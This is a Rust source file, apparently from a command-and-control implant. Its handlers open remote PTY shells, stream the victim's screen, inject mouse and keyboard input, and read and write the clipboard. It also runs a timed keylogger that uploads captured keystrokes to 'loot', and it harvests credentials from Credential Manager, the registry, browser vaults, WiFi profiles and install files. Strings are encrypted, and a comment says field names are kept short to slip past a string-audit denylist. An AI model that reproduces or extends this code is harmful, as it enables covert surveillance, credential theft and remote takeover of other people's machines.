// src/agent/handlers/interactive.rs - PTY shell sessions, screen
// streaming, remote input injection (feature: interactive access).
//
// These commands ride the normal session command channel. Long-lived
// output (console bytes, screen frames) is streamed upstream as
// CommandResponses with PTY_*/STREAM_* wire prefixes by the pty/stream
// managers; the handlers below only validate, mutate state and produce
// the immediate ack reply.

use crate::agent::{input, pty, stream};
use crate::strcrypt_rt;
use strcrypt::aes_str;

use super::{AgentAction, DispatchResult, HandlerContext};

fn ok(msg: String) -> DispatchResult {
    DispatchResult::Reply(msg, String::new(), 0, AgentAction::None)
}

fn err(msg: String) -> DispatchResult {
    DispatchResult::Reply(String::new(), msg, 1, AgentAction::None)
}

// ── PTY shell sessions ─────────────────────────────────────────────────

/// shell:pty_open <id> <shell> <cols> <rows>
pub(crate) fn handle_pty_open(ctx: &HandlerContext, args: &str, req_id: u64) -> DispatchResult {
    let (id, shell, cols, rows) = match pty::parse_open_args(args) {
        Ok(v) => v,
        Err(e) => return err(e),
    };
    let res = match pty::manager().lock() {
        Ok(mut m) => m.open(&id, &shell, cols, rows, ctx.tx.clone(), req_id),
        Err(_) => Err(aes_str!("pty manager lock poisoned")),
    };
    match res {
        Ok(meta) => ok(pty::wire_pty_opened(&meta.id, meta.cols, meta.rows)),
        Err(e) => err(e),
    }
}

/// shell:pty_write <id> <b64>
pub(crate) fn handle_pty_write(args: &str) -> DispatchResult {
    let (id, data) = match pty::parse_id_and_b64(args) {
        Ok(v) => v,
        Err(e) => return err(e),
    };
    let res = match pty::manager().lock() {
        Ok(mut m) => m.write(&id, &data),
        Err(_) => Err(aes_str!("pty manager lock poisoned")),
    };
    match res {
        Ok(()) => ok(String::new()),
        Err(e) => err(e),
    }
}

/// shell:pty_resize <id> <cols> <rows>
pub(crate) fn handle_pty_resize(args: &str) -> DispatchResult {
    let (id, cols, rows) = match pty::parse_resize_args(args) {
        Ok(v) => v,
        Err(e) => return err(e),
    };
    let res = match pty::manager().lock() {
        Ok(mut m) => m.resize(&id, cols, rows),
        Err(_) => Err(aes_str!("pty manager lock poisoned")),
    };
    match res {
        Ok(()) => ok(format!("{} {}", aes_str!("resized:"), id)),
        Err(e) => err(e),
    }
}

/// shell:pty_close <id>
pub(crate) fn handle_pty_close(args: &str) -> DispatchResult {
    let id = args.trim();
    if !pty::valid_pty_id(id) {
        return err(aes_str!("invalid pty id"));
    }
    let res = match pty::manager().lock() {
        Ok(mut m) => m.close(id),
        Err(_) => Err(aes_str!("pty manager lock poisoned")),
    };
    match res {
        Ok(meta) => ok(format!("{} {} ({})", aes_str!("closed:"), meta.id, meta.shell)),
        Err(e) => err(e),
    }
}

/// shell:pty_list - JSON array of session metadata. Short keys: field
/// names land in the agent binary (string audit denylist), so avoid
/// verbose schema words like "exit_code" here.
pub(crate) fn handle_pty_list() -> DispatchResult {
    let list = match pty::manager().lock() {
        Ok(m) => m.list(),
        Err(_) => return err(aes_str!("pty manager lock poisoned")),
    };
    let json: Vec<serde_json::Value> = list.iter().map(|p| serde_json::json!({
        "id": p.id,
        "shell": p.shell,
        "cols": p.cols,
        "rows": p.rows,
        "alive": p.status == pty::PtyStatus::Alive,
        "code": p.exit_code,
        "ts": p.started_at,
    })).collect();
    ok(serde_json::to_string(&json).unwrap_or_else(|_| "[]".into()))
}

// ── Screen streaming ───────────────────────────────────────────────────

/// stream:start <id> <fps> <quality> <monitor|->
pub(crate) fn handle_stream_start(ctx: &HandlerContext, args: &str, req_id: u64) -> DispatchResult {
    let (id, cfg) = match stream::parse_start_args(args) {
        Ok(v) => v,
        Err(e) => return err(e),
    };
    let res = match stream::manager().lock() {
        Ok(mut m) => m.start(&id, cfg, ctx.tx.clone(), req_id),
        Err(_) => Err(aes_str!("stream manager lock poisoned")),
    };
    match res {
        Ok(meta) => ok(format!(
            "{} {} ({} fps, q{}, {})",
            aes_str!("stream started:"), meta.id, meta.fps, meta.quality,
            match meta.monitor {
                Some(i) => format!("{} {}", aes_str!("monitor"), i),
                None => aes_str!("primary monitor"),
            },
        )),
        Err(e) => err(e),
    }
}

/// stream:stop <id|all>
pub(crate) fn handle_stream_stop(args: &str) -> DispatchResult {
    let id = args.trim();
    if id != "all" && !stream::valid_stream_id(id) {
        return err(aes_str!("invalid stream id"));
    }
    match stream::manager().lock() {
        Ok(mut m) => match m.stop(id) {
            Ok(msg) => ok(msg),
            Err(e) => err(e),
        },
        Err(_) => err(aes_str!("stream manager lock poisoned")),
    }
}

/// stream:list - JSON array of active stream metadata.
pub(crate) fn handle_stream_list() -> DispatchResult {
    let list = match stream::manager().lock() {
        Ok(m) => m.list(),
        Err(_) => return err(aes_str!("stream manager lock poisoned")),
    };
    let json: Vec<serde_json::Value> = list.iter().map(|s| serde_json::json!({
        "id": s.id,
        "fps": s.fps,
        "quality": s.quality,
        "monitor": s.monitor,
        "started_at": s.started_at,
    })).collect();
    ok(serde_json::to_string(&json).unwrap_or_else(|_| "[]".into()))
}

// ── Remote input ───────────────────────────────────────────────────────

/// input:mouse <json> / input:key <json> - the payload is one input
/// event; see agent::input::InputEvent for the shape.
pub(crate) fn handle_input_event(args: &str) -> DispatchResult {
    match input::apply_json(args) {
        Ok(()) => ok(String::new()),
        Err(e) => err(e),
    }
}

// ── Clipboard ──────────────────────────────────────────────────────────

/// clipboard:get - returns the session clipboard text, base64-encoded so
/// it survives the command-reply channel untouched.
pub(crate) fn handle_clipboard_get() -> DispatchResult {
    match input::clipboard_get() {
        Ok(text) => {
            use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
            ok(BASE64.encode(text.as_bytes()))
        }
        Err(e) => err(e),
    }
}

/// clipboard:set <base64> - replaces the session clipboard text.
pub(crate) fn handle_clipboard_set(args: &str) -> DispatchResult {
    use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
    let bytes = match BASE64.decode(args.trim()) {
        Ok(b) => b,
        Err(_) => return err(aes_str!("clipboard:set: invalid base64")),
    };
    let text = match String::from_utf8(bytes) {
        Ok(t) => t,
        Err(_) => return err(aes_str!("clipboard:set: payload is not utf-8")),
    };
    match input::clipboard_set(&text) {
        Ok(()) => ok(String::new()),
        Err(e) => err(e),
    }
}

// ── Timed keylog ───────────────────────────────────────────────────────

/// keylog:timed [minutes] - capture keystrokes for N minutes (default 10),
/// then stop and upload the decrypted capture to server loot as
/// rcm_keylog_<ts>.txt. The hook runs on its own thread (keylogger::start
/// spawns it); the timer + upload run on a spawned task, so the command
/// loop is never blocked.
pub(crate) fn handle_keylog_timed(ctx: &HandlerContext, args: &str, req_id: u64) -> DispatchResult {
    let minutes: u64 = match args.trim() {
        "" => 10,
        s => match s.parse::<u64>() {
            Ok(m) if (1..=1440).contains(&m) => m,
            _ => {
                return err(aes_str!(
                    "keylog:timed: minutes must be 1-1440 (default 10)"
                ))
            }
        },
    };
    let ctx = HandlerContext {
        proxy_handle: ctx.proxy_handle.clone(),
        rportfwd_handles: ctx.rportfwd_handles.clone(),
        ext_manager: ctx.ext_manager.clone(),
        job_manager: ctx.job_manager.clone(),
        c2_host: ctx.c2_host.clone(),
        tx: ctx.tx.clone(),
        pivot_mgr: ctx.pivot_mgr.clone(),
        verify_key: ctx.verify_key,
        build_id: ctx.build_id.clone(),
    };
    // The blocking capture + encrypted-staging upload run on
    // spawn_blocking (main runtime), where blocking_send is legal. The
    // raw capture is sealed at rest in an unnamed temp dir, decrypted in
    // memory for the wire, and wiped after; the JOB_FINAL output carries
    // the KEYLOG_DUMP marker so the server writes the metadata XML next
    // to the artifact under output/keylogger/.
    let tx = ctx.tx.clone();
    let work = move |sink: crate::agent::jobs::JobOutputSink| async move {
            let dump = tokio::task::spawn_blocking(move || {
                let _ = crate::agent::keylogger::start();
                std::thread::sleep(std::time::Duration::from_secs(minutes.saturating_mul(60)));
                let _ = crate::agent::keylogger::stop();
                let logs = crate::agent::keylogger::get_logs();
                if logs.is_empty() {
                    return String::new();
                }
                // Raw capture artifact (JSONL, marker stripped) -> sealed,
                // uploaded to output/keylogger/, wiped.
                let body = logs
                    .strip_prefix(&format!("{}\n", aes_str!("KEYLOG_DUMP:")))
                    .unwrap_or(&logs)
                    .to_string();
                let rel = format!(
                    "keylog-{}.txt",
                    chrono::Utc::now().format("%Y%m%d_%H%M%S")
                );
                let mut staging = match crate::agent::staging::Staging::create() {
                    Ok(s) => s,
                    Err(_) => return logs,
                };
                let _ = staging.seal_bytes(&rel, body.as_bytes());
                crate::agent::loot::upload_staging_blocking(
                    &tx,
                    req_id,
                    &staging,
                    crate::agent::loot::UploadDest::Output("output/keylogger"),
                );
                staging.wipe();
                logs
            })
            .await
            .unwrap_or_default();
            if dump.is_empty() {
                sink.send_chunk(&aes_str!("(no keystrokes captured)")).await;
                (String::new(), String::new(), 0)
            } else {
                sink.send_lines(&dump).await;
                (dump, String::new(), 0)
            }
    };
    let job_id = match ctx.job_manager.lock() {
        Ok(mut mgr) => mgr.spawn(aes_str!("keylog timed").to_string(), req_id, work),
        Err(_) => return err(aes_str!("job manager lock poisoned")),
    };
    ok(format!(
        "{} {} {}",
        aes_str!("Job"),
        job_id,
        aes_str!("started (keylog timed); capture uploads to loot under output/keylogger when done")
    ))
}

// ── Credential loot ────────────────────────────────────────────────────

/// loot:creds - collect credentials from every reachable source
/// (Credential Manager, registry autologon/PuTTY, browser vault files,
/// WiFi profiles, unattended-install files) and upload the report dir to
/// server loot. Collection runs on a spawned task.
pub(crate) fn handle_loot_creds(ctx: &HandlerContext, req_id: u64) -> DispatchResult {
    let ctx = HandlerContext {
        proxy_handle: ctx.proxy_handle.clone(),
        rportfwd_handles: ctx.rportfwd_handles.clone(),
        ext_manager: ctx.ext_manager.clone(),
        job_manager: ctx.job_manager.clone(),
        c2_host: ctx.c2_host.clone(),
        tx: ctx.tx.clone(),
        pivot_mgr: ctx.pivot_mgr.clone(),
        verify_key: ctx.verify_key,
        build_id: ctx.build_id.clone(),
    };
    // Runtime-free background collection: collect_blocking() uploads
    // with blocking_send() from this plain std thread, so no tokio
    // runtime is involved anywhere in the path.
    std::thread::spawn(move || {
        let msg = crate::agent::loot::collect_blocking(&ctx, req_id);
        crate::agent::pty::send_wire(&ctx.tx, req_id, msg);
    });
    ok("loot:creds: collecting credentials in the background; report uploads to loot".to_string())
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn reply_parts(r: DispatchResult) -> (String, String, i32) {
        match r {
            DispatchResult::Reply(o, e, c, _) => (o, e, c),
            _ => panic!("expected Reply"),
        }
    }

    #[test]
    fn pty_write_rejects_bad_args() {
        let (_, e, c) = reply_parts(handle_pty_write("nonsense"));
        assert_ne!(c, 0);
        assert!(!e.is_empty());
    }

    #[test]
    fn pty_resize_rejects_bad_args() {
        let (_, e, c) = reply_parts(handle_pty_resize("x 1"));
        assert_ne!(c, 0);
        assert!(!e.is_empty());
    }

    #[test]
    fn pty_close_rejects_bad_id() {
        let (_, e, c) = reply_parts(handle_pty_close("bad|id"));
        assert_ne!(c, 0);
        assert!(!e.is_empty());
    }

    #[test]
    fn pty_list_returns_json_array() {
        let (o, _, c) = reply_parts(handle_pty_list());
        assert_eq!(c, 0);
        let v: serde_json::Value = serde_json::from_str(&o).unwrap();
        assert!(v.is_array());
    }

    #[test]
    fn stream_stop_validates_id() {
        let (_, e, c) = reply_parts(handle_stream_stop("bad|id"));
        assert_ne!(c, 0);
        assert!(!e.is_empty());
    }

    #[test]
    fn stream_list_returns_json_array() {
        let (o, _, c) = reply_parts(handle_stream_list());
        assert_eq!(c, 0);
        let v: serde_json::Value = serde_json::from_str(&o).unwrap();
        assert!(v.is_array());
    }

    #[test]
    fn input_event_rejects_garbage() {
        let (_, e, c) = reply_parts(handle_input_event("not json"));
        assert_ne!(c, 0);
        assert!(!e.is_empty());
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn input_event_valid_json_but_platform_error() {
        // Validation passes, injection reports the platform gap.
        let (_, e, c) = reply_parts(handle_input_event(r#"{"t":"move","x":0.5,"y":0.5}"#));
        assert_ne!(c, 0);
        assert!(e.contains("Windows"), "unexpected: {}", e);
    }
}
